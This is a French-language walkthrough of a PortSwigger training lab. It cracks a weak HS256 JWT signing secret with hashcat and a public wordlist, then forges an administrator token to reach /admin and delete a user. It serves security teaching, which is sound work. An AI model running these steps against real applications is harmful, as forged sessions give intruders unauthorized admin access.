---
icon: id-card
---

# Bypass de l’authentification JWT avec une clé faible

### JWT authentication bypass via weak signing key

{% embed url="https://portswigger.net/web-security/jwt/lab-jwt-authentication-bypass-via-weak-signing-key" %}

**Description du laboratoire**

Ce laboratoire utilise un mécanisme de session basé sur les JWT.\
La clé secrète utilisée pour **signer et vérifier les tokens est extrêmement faible**, ce qui permet de la **bruteforcer facilement** à l’aide d’une liste de secrets courants.

Objectif :

* Retrouver la clé secrète utilisée par le serveur.
* Forger un JWT valide avec cette clé afin d’accéder au panneau d’administration `/admin`.
* Supprimer l’utilisateur **carlos**.

Identifiants fournis :\
`wiener:peter`

**JWT initial récupéré**

{% code overflow="wrap" %}
```bash
eyJraWQiOiIzY2YwN2U1OC03N2RkLTQ5MjItYThiMi03MDJjZTdlNWI2ZTAiLCJhbGciOiJIUzI1NiJ9.eyJpc3MiOiJwb3J0c3dpZ2dlciIsImV4cCI6MTc2NzUzMzIxMywic3ViIjoid2llbmVyIn0.kjImRYXxwKADFnrNT6GRsF3eHmD5IDqvTwpLBuHaKv4
```
{% endcode %}

On observe que l’algorithme utilisé est **HS256**, donc un algorithme **symétrique** reposant sur un secret partagé.

**Bruteforce de la clé secrète**

Nous utilisons une liste de secrets JWT courants :

```bash
wget https://raw.githubusercontent.com/wallarm/jwt-secrets/refs/heads/master/jwt.secrets.list
```

{% embed url="https://raw.githubusercontent.com/wallarm/jwt-secrets/refs/heads/master/jwt.secrets.list" %}

Puis lancement de l’attaque par force brute avec **hashcat** :

```bash
hashcat -a 0 jwt jwt.secrets.list
```

<figure><img src="../../.gitbook/assets/image (176).png" alt=""><figcaption></figcaption></figure>

Résultat :

* Clé secrète trouvée : **`secret1`**

<figure><img src="../../.gitbook/assets/image (177).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (178).png" alt=""><figcaption></figcaption></figure>

**Préparation de la clé pour la signature**

L’extension **JWT Editor** attend la clé au format Base64.

Encodage de la clé :

```bash
c2VjcmV0MQ==
```

<figure><img src="../../.gitbook/assets/image (179).png" alt=""><figcaption></figcaption></figure>

Création d’une clé symétrique dans JWT Editor :

```json
{
    "kty": "oct",
    "kid": "caa550f1-7d46-472b-a09f-8fa958937e48",
    "k": "c2VjcmV0MQ=="
}
```

<figure><img src="../../.gitbook/assets/image (180).png" alt=""><figcaption></figcaption></figure>

Un identifiant de clé (`kid`) est alors généré et utilisé pour signer le token.

<figure><img src="../../.gitbook/assets/image (181).png" alt=""><figcaption></figcaption></figure>

**Modification du JWT**

* Interception de la requête contenant le JWT.
* Modification du champ `sub` :
  * `wiener` → `administrator`

<figure><img src="../../.gitbook/assets/image (182).png" alt=""><figcaption></figcaption></figure>

Re-signature du token avec la clé secrète trouvée

<figure><img src="../../.gitbook/assets/image (183).png" alt=""><figcaption></figcaption></figure>

JWT final forgé :

```bash
eyJraWQiOiI5MTVjNmE0Yy1iNzA3LTRmMmYtOTU3Ny05ODdhNWNhMzM1YjYiLCJhbGciOiJIUzI1NiJ9.eyJpc3MiOiJwb3J0c3dpZ2dlciIsImV4cCI6MTc2NzUzNDY3MSwic3ViIjoiYWRtaW5pc3RyYXRvciJ9.8VSJ5AinItZtayGFFfgsGidQuEIcxlzY6clVk1moITQ
```

**Résultat**

* Le serveur accepte le JWT signé avec la clé faible.
* Accès réussi au panneau `/admin`.
* L’utilisateur est reconnu comme **administrateur**.
* Le laboratoire est validé après suppression de l’utilisateur **carlos**.

<figure><img src="../../.gitbook/assets/image (184).png" alt=""><figcaption></figcaption></figure>
